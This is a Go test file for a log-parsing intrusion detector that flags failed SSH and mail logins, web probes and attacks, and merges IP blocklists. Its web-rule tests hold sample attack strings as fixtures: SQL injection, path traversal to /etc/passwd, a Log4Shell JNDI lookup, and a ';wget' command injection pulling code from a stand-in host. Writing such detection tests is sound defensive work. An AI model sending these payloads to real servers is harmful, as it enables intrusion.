package shield

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"
)

func TestParseSSH(t *testing.T) {
	bad := map[string]string{
		"Failed password for root from 203.0.113.5 port 4242 ssh2":                                                     "203.0.113.5",
		"Failed password for invalid user admin from 2001:db8::5 port 4242 ssh2":                                       "2001:db8::5",
		"Connection closed by authenticating user root 203.0.113.5 port 4242 [preauth]":                                "203.0.113.5",
		"Connection reset by invalid user a b 203.0.113.5 port 4242 [preauth]":                                         "203.0.113.5",
		"error: maximum authentication attempts exceeded for root from 203.0.113.5 port 1 ssh2 [preauth]":              "203.0.113.5",
		"Unable to negotiate with 203.0.113.5 port 1: no matching key exchange method found. Their offer: x [preauth]": "203.0.113.5",
		"banner exchange: Connection from 203.0.113.5 port 1: invalid format":                                          "203.0.113.5",
		// A user name that imitates the end of the line must not matter.
		"Failed password for invalid user x from 198.51.100.1 port 1 ssh2 from 203.0.113.5 port 4242 ssh2": "203.0.113.5",
		"Connection closed by invalid user 198.51.100.1 port 1 [preauth] 203.0.113.5 port 4242 [preauth]":  "203.0.113.5",
	}
	for msg, ip := range bad {
		if ev, ok := ParseSSH(msg); !ok || ev.IP.String() != ip || ev.Rule != "ssh" {
			t.Errorf("%q: %v %+v", msg, ok, ev)
		}
	}
	for _, msg := range []string{
		"Accepted publickey for root from 203.0.113.5 port 4242 ssh2: ED25519 SHA256:x",
		"Disconnected from user root 203.0.113.5 port 4242",
		"Connection closed by 203.0.113.5 port 4242",
		"Failed password for root from bad port 4242 ssh2",
	} {
		if ev, ok := ParseSSH(msg); ok {
			t.Errorf("%q counted: %+v", msg, ev)
		}
	}
}

func TestParseMail(t *testing.T) {
	ev, ok := ParseDovecot("imap-login: Info: Disconnected: Connection closed (auth failed, 1 attempts in 2 secs): user=<a@b.ro, rip=198.51.100.1, lip=x>, method=PLAIN, rip=203.0.113.5, lip=192.0.2.1, TLS, session=<x>")
	if !ok || ev.IP.String() != "203.0.113.5" || ev.Rule != "mail_auth" {
		t.Fatalf("%v %+v", ok, ev)
	}
	if _, ok := ParseDovecot("imap-login: Info: Login: user=<a@b.ro>, method=PLAIN, rip=203.0.113.5, lip=192.0.2.1"); ok {
		t.Fatal("good login counted")
	}
	pre := "2026-12-25 10:00:00 "
	for line, rule := range map[string]string{
		`dovecot_login authenticator failed for (User) [203.0.113.5]:4242: 535 Incorrect authentication data (set_id=x)`:                                  "mail_auth",
		`dovecot_plain authenticator failed for host.example ([198.51.100.1]) [203.0.113.5]: 535 Incorrect authentication data (set_id=x)`:                "mail_auth",
		`H=(x) [203.0.113.5]:4242 F=<a@b.c> rejected RCPT <d@e.f>: Relay interzis`:                                                                        "smtp_abuse",
		`H=host.example (x) [203.0.113.5]:4242 X=TLS1.3 CV=no F=<a@b.c> rejected RCPT <d@e.f>: Unrouteable address`:                                       "smtp_abuse",
		`SMTP protocol synchronization error (input sent without waiting for greeting): rejected connection from H=[203.0.113.5]:4242 input="GET / HTTP"`: "smtp_abuse",
		`SMTP call from [203.0.113.5]:4242 dropped: too many syntax or protocol errors (last command was "x", NULL)`:                                      "smtp_abuse",
	} {
		ev, ok := ParseExim(pre + line)
		if !ok || ev.IP.String() != "203.0.113.5" || ev.Rule != rule {
			t.Errorf("%s: %v %+v", line, ok, ev)
		}
	}
	for _, line := range []string{
		`1abc-000-00 <= a@b.c H=(x) [203.0.113.5]:4242 P=esmtps S=1 T="rejected RCPT <x>: Relay interzis"`,
		`H=(x) [203.0.113.5]:4242 F=<a@b.c> temporarily rejected RCPT <d@e.f>: try later`,
	} {
		if ev, ok := ParseExim(pre + line); ok {
			t.Errorf("%s counted: %+v", line, ev)
		}
	}
}

func TestParseJournal(t *testing.T) {
	msg := "Failed password for root from 203.0.113.5 port 4242 ssh2"
	line := func(unit string, m any) []byte {
		b, _ := json.Marshal(map[string]any{"_SYSTEMD_UNIT": unit, "MESSAGE": m})
		return b
	}
	if _, ok := ParseJournal(line("ssh.service", msg)); !ok {
		t.Fatal("ssh.service")
	}
	var bytes []int
	for _, c := range []byte(msg) {
		bytes = append(bytes, int(c))
	}
	if _, ok := ParseJournal(line("sshd.service", bytes)); !ok {
		t.Fatal("message as bytes")
	}
	if _, ok := ParseJournal(line("hpanel-cron.service", msg)); ok {
		t.Fatal("another unit imitated sshd")
	}
}

func rulesOf(t *testing.T, line string) []string {
	t.Helper()
	r, ok := ParseWeb(line)
	if !ok {
		t.Fatalf("not parsed: %s", line)
	}
	var out []string
	for _, e := range r.Events() {
		if e.Rule != "web_flood" {
			out = append(out, e.Rule)
		}
	}
	return out
}

func TestWebRules(t *testing.T) {
	const ua = "Mozilla/5.0 (Windows NT 10.0)"
	for line, want := range map[string]string{
		`"203.0.113.5|403|site_a|GET /.env HTTP/1.1|` + ua + `|"`:                                               "web_probe,web_scan",
		`"203.0.113.5|404|site_a|GET /%2egit/config HTTP/1.1|` + ua + `|"`:                                      "web_probe,web_scan",
		`"203.0.113.5|404|site_a|GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1|` + ua + `|"`: "web_probe,web_scan",
		`"203.0.113.5|200|site_a|GET /?id=1%20UNION%20ALL%20SELECT%201,2 HTTP/1.1|` + ua + `|"`:                 "web_attack",
		`"203.0.113.5|200|site_a|GET /?f=..%252f..%252f..%252fetc%252fpasswd HTTP/1.1|` + ua + `|"`:             "web_attack",
		`"203.0.113.5|200|site_a|GET /?x=$%7Bjndi:ldap://e/a%7D HTTP/1.1|` + ua + `|"`:                          "web_attack",
		`"203.0.113.5|200|site_a|GET /?c=1;wget+http://e/x HTTP/1.1|` + ua + `|"`:                               "web_attack",
		`"203.0.113.5|200|site_a|GET / HTTP/1.1|sqlmap/1.8 (https://sqlmap.org)|"`:                              "web_tool",
		`"203.0.113.5|200|site_a|POST /wp-login.php HTTP/1.1|` + ua + `|"`:                                      "web_login",
		`"203.0.113.5|203|webmail_a_ro|POST /?/Json/&q[]=/0/ HTTP/1.1|` + ua + `|"`:                             "web_login",
		`"203.0.113.5|200|site_a|POST /xmlrpc.php HTTP/1.1|` + ua + `|"`:                                        "web_xmlrpc",
		`"203.0.113.5|404|site_a|GET /pagina-veche HTTP/1.1|` + ua + `|"`:                                       "web_scan",
		`"203.0.113.5|200|site_a|GET / HTTP/1.1|Mozilla/5.0 (compatible; GPTBot/1.2)|"`:                         "web_ai",
		// Ordinary traffic.
		`"203.0.113.5|200|webmail_a_ro|POST /?/Json/&q[]=/0/ HTTP/1.1|` + ua + `|"`:                                         "",
		`"203.0.113.5|302|site_a|POST /wp-login.php HTTP/1.1|` + ua + `|"`:                                                  "",
		`"203.0.113.5|404|site_a|GET /img/logo.png HTTP/1.1|` + ua + `|"`:                                                   "",
		`"203.0.113.5|200|site_a|GET /search?q=select+a+union+member&sort=asc;page=2 HTTP/1.1|` + ua + `|"`:                 "",
		`"203.0.113.5|200|site_a|GET /blog/drop-table-lamp?ref=a|b HTTP/1.1|` + ua + `|"`:                                   "",
		`"203.0.113.5|404|panel_a_ro|GET /dbadmin/3/index.php?sql_query=SELECT+1+UNION+SELECT+user() HTTP/1.1|` + ua + `|"`: "",
		`"203.0.113.5|404|site_a|GET /dbadmin/3/index.php?q=1+UNION+SELECT+user() HTTP/1.1|` + ua + `|"`:                    "web_attack,web_scan",
		`"203.0.113.5|200|site_a|GET /phpmyadmin/ HTTP/1.1|` + ua + `|"`:                                                    "",
		`"203.0.113.5|200|site_a|GET /.well-known/acme-challenge/x HTTP/1.1|` + ua + `|"`:                                   "",
		`"203.0.113.5|200|site_a|GET /wp-admin/load-scripts.php?c=1&load%5Bchunk_0%5D=jquery-core HTTP/1.1|` + ua + `|"`:    "",
	} {
		if got := strings.Join(rulesOf(t, line), ","); got != want {
			t.Errorf("%s\n got %q, want %q", line, got, want)
		}
	}
	r, _ := ParseWeb(`"203.0.113.5|404|site_a|GET /a|b HTTP/1.1|x|y|203.0.113.5"`)
	if !r.Proxied || r.URI != "/a|b" || r.Agent != "x|y" || r.Site() != "a" {
		t.Fatalf("%+v", r)
	}
	if r, _ := ParseWeb(`"203.0.113.5|404|site_a|GET / HTTP/1.1|x|-"`); r.Proxied {
		t.Fatal("no header taken for a proxy")
	}
	// A visitor's own headers cannot hide the request or claim a proxy.
	r, _ = ParseWeb(`"203.0.113.5|403|site_a|GET /.env HTTP/1.1| HTTP/1.1|x|GET / HTTP/1.1|y|198.51.100.1"`)
	if r.Proxied || r.Path != "/.env" {
		t.Fatalf("%+v", r)
	}
	if _, ok := ParseWeb("junk"); ok {
		t.Fatal("junk parsed")
	}
}

func TestLists(t *testing.T) {
	in := `# comment
1.2.3.4
1.2.3.0/24 ; SBL1
{"cidr":"5.6.0.0/16","sblid":"x"}
{"type":"metadata"}
10.0.0.0/8
192.168.1.1
0.0.0.0/0
2.0.0.0/7
2001:db8:1::/48
::ffff:9.9.9.9
bogus
`
	var got []string
	for _, p := range Merge(ParseList(strings.NewReader(in))) {
		got = append(got, p.String())
	}
	if !slices.Equal(got, []string{"1.2.3.0/24", "5.6.0.0/16", "9.9.9.9/32", "2001:db8:1::/48"}) {
		t.Fatalf("%v", got)
	}
}

func BenchmarkWebLine(b *testing.B) {
	l := `"203.0.113.5|200|site_a|GET /wp-content/themes/x/assets/js/main.min.js?ver=6.5.2 HTTP/1.1|Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36|"`
	for i := 0; i < b.N; i++ {
		r, _ := ParseWeb(l)
		r.Events()
	}
}

func TestCloudRules(t *testing.T) {
	const ua = "Mozilla/5.0 (Windows NT 10.0)"
	for line, want := range map[string]string{
		"207|PROPFIND /dav/spaces/a/.env":             "user",
		"201|PUT /dav/spaces/a/wp-login.php":          "user",
		"404|GET /dav/spaces/a/.git/config":           "user",
		"401|GET /dav/spaces/a/.env":                  "",
		"404|GET /.env":                               "web_probe,web_scan",
		"401|GET /graph/v1.0/me":                      "",
		"404|GET /pagina":                             "web_scan",
		"200|GET /?id=1%20UNION%20ALL%20SELECT%201,2": "web_attack",
	} {
		st, req, _ := strings.Cut(line, "|")
		r, ok := ParseWeb(`"203.0.113.5|` + st + `|site_a|` + req + ` HTTP/1.1|` + ua + `|"`)
		if !ok {
			t.Fatal(line)
		}
		got := "user"
		if !r.cloudUser() {
			var out []string
			for _, e := range r.cloudEvents(r.Events()) {
				if e.Rule == "web_flood" {
					continue
				}
				out = append(out, e.Rule)
			}
			got = strings.Join(out, ",")
		}
		if got != want {
			t.Errorf("%s: got %q, want %q", line, got, want)
		}
	}
}
